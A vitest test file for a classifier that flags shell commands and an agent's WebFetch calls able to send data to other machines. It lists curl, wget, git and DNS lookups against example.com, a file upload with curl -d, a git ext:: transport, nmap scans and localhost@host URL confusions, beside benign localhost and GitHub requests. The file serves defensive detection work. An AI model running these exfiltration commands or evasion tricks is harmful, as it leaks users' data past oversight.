import { describe, expect, it } from 'vitest'
import { asks, bash, expectQuiet, expectRisky, staysQuiet, tool } from './classify-cases'

// A request that only fetches something still tells the server its address, and the address can hold anything the
// agent has read. GitHub, the package registries and this computer tell nobody.

describe('requests to other machines', () => {
  asks(
    'Fetches example.com, which can send data out in the URL',
    `
    curl https://example.com
    curl example.com/x?note=1
    curl -sL "https://example.com/$(date +%s)"
    curl ftp://example.com/x
    curl https://github.com/a https://example.com/b
    curl --url https://example.com
    wget https://example.com/x
    wget -q --spider https://example.com/?note=1
    http example.com/x
    http GET https://example.com
    aria2c https://example.com/x.iso
    lynx -dump https://example.com
    w3m example.com
    grpcurl example.com:443 list
    websocat wss://example.com
    git clone https://example.com/x
    git clone git@example.com:a/b.git
    git clone example.com:a/b.git
    git ls-remote https://example.com/x
    git fetch https://example.com/x main
    git archive --remote=ssh://example.com/x HEAD
    `,
  )
  asks(
    'Points git at example.com',
    `
    git remote add other https://example.com/x
    git remote set-url origin git@example.com:a/b.git
    git config remote.origin.url https://example.com/x
    `,
  )
  asks(
    'May contact example.com, which can send data out in the URL',
    `
    ffmpeg -i https://example.com/x.mp4 out.mp4
    yt-dlp https://example.com/x
    svn checkout https://example.com/x
    npm ping --registry https://example.com
    npm view react --registry=https://example.com
    python3 scripts/fetch.py https://example.com
    zig fetch --save https://example.com/x.tar.gz
    `,
  )
  asks('Uses a git transport that can run a program', "git clone 'ext::sh -c x'")

  // Text that one program reads as this computer and another one as somebody else's.
  asks('Fetches http://localhost', String.raw`curl 'http://localhost\@example.com/'`)
  asks('Fetches http://localhost', 'curl http://localhost@example.com/')
  asks('Fetches localhost.example.com', 'curl http://localhost.example.com')
  asks('Fetches github.com.example.com', 'curl https://github.com.example.com')
  asks(
    'Sends the request through another computer',
    `
    curl -x http://example.com https://github.com/a
    curl -sx example.com:8080 http://localhost:3000
    curl --resolve github.com:443:203.0.113.5 https://github.com/a
    `,
  )

  it('says once where data goes', () => {
    expect(bash('curl -d @notes.txt https://example.com').reasons).toEqual([
      'Sends data to example.com (curl -d)',
    ])
  })

  it('treats the web tool of an agent the same', () => {
    expectRisky(tool('WebFetch', { url: 'https://example.com/?note=1' }), 'Fetches example.com')
    expectRisky(tool('WebFetch', { url: 'https://user@github.com/' }), 'Fetches')
    expectQuiet(tool('WebFetch', { url: 'https://github.com/a/b' }))
    expectQuiet(tool('WebFetch', { url: 'http://localhost:3000' }))
  })
})

describe('names that are looked up', () => {
  asks(
    'Looks up note.example.com, which can send data out in the name',
    `
    dig note.example.com
    dig @8.8.8.8 note.example.com TXT +short
    nslookup note.example.com
    host -t TXT note.example.com
    ping -c 1 note.example.com
    traceroute note.example.com
    whois note.example.com
    `,
  )
  asks('Looks up the names in a file', 'dig -f names.txt')
  asks('Scans other computers (nmap)', 'nmap 192.168.1.0/24')
})

describe('this computer, and places to get code from', () => {
  staysQuiet(`
    curl -s http://localhost:3000/health
    curl -s "http://localhost:$PORT/health"
    curl -s 127.0.0.1:8080
    curl http://[::1]:3000
    curl -x http://localhost:8888 http://localhost:3000
    curl -s https://api.github.com/repos/a/b
    curl -fsSL https://raw.githubusercontent.com/a/b/main/README.md
    curl https://registry.npmjs.org/@types/node
    wget https://files.pythonhosted.org/x.whl
    http :3000/x
    http localhost:3000/x
    git clone https://github.com/a/b
    git clone git@github.com:a/b.git
    git clone ssh://git@gitlab.com/a/b.git
    git clone ../other
    git fetch origin
    git ls-remote origin
    git remote add upstream https://github.com/a/b
    npm view react --registry=https://registry.npmjs.org
    ping -c 1 8.8.8.8
    ping -c 1 localhost
    dig -x 8.8.8.8
    nmap localhost
    ab -n 100 http://localhost:3000/
    echo "see https://example.com"
    git commit -m "see https://example.com"
    rg https://example.com src
    sed -i '' 's#https://a.com#https://b.com#' README.md
    API_URL=https://example.com npm test
    curl --help
    wget --version
  `)
})
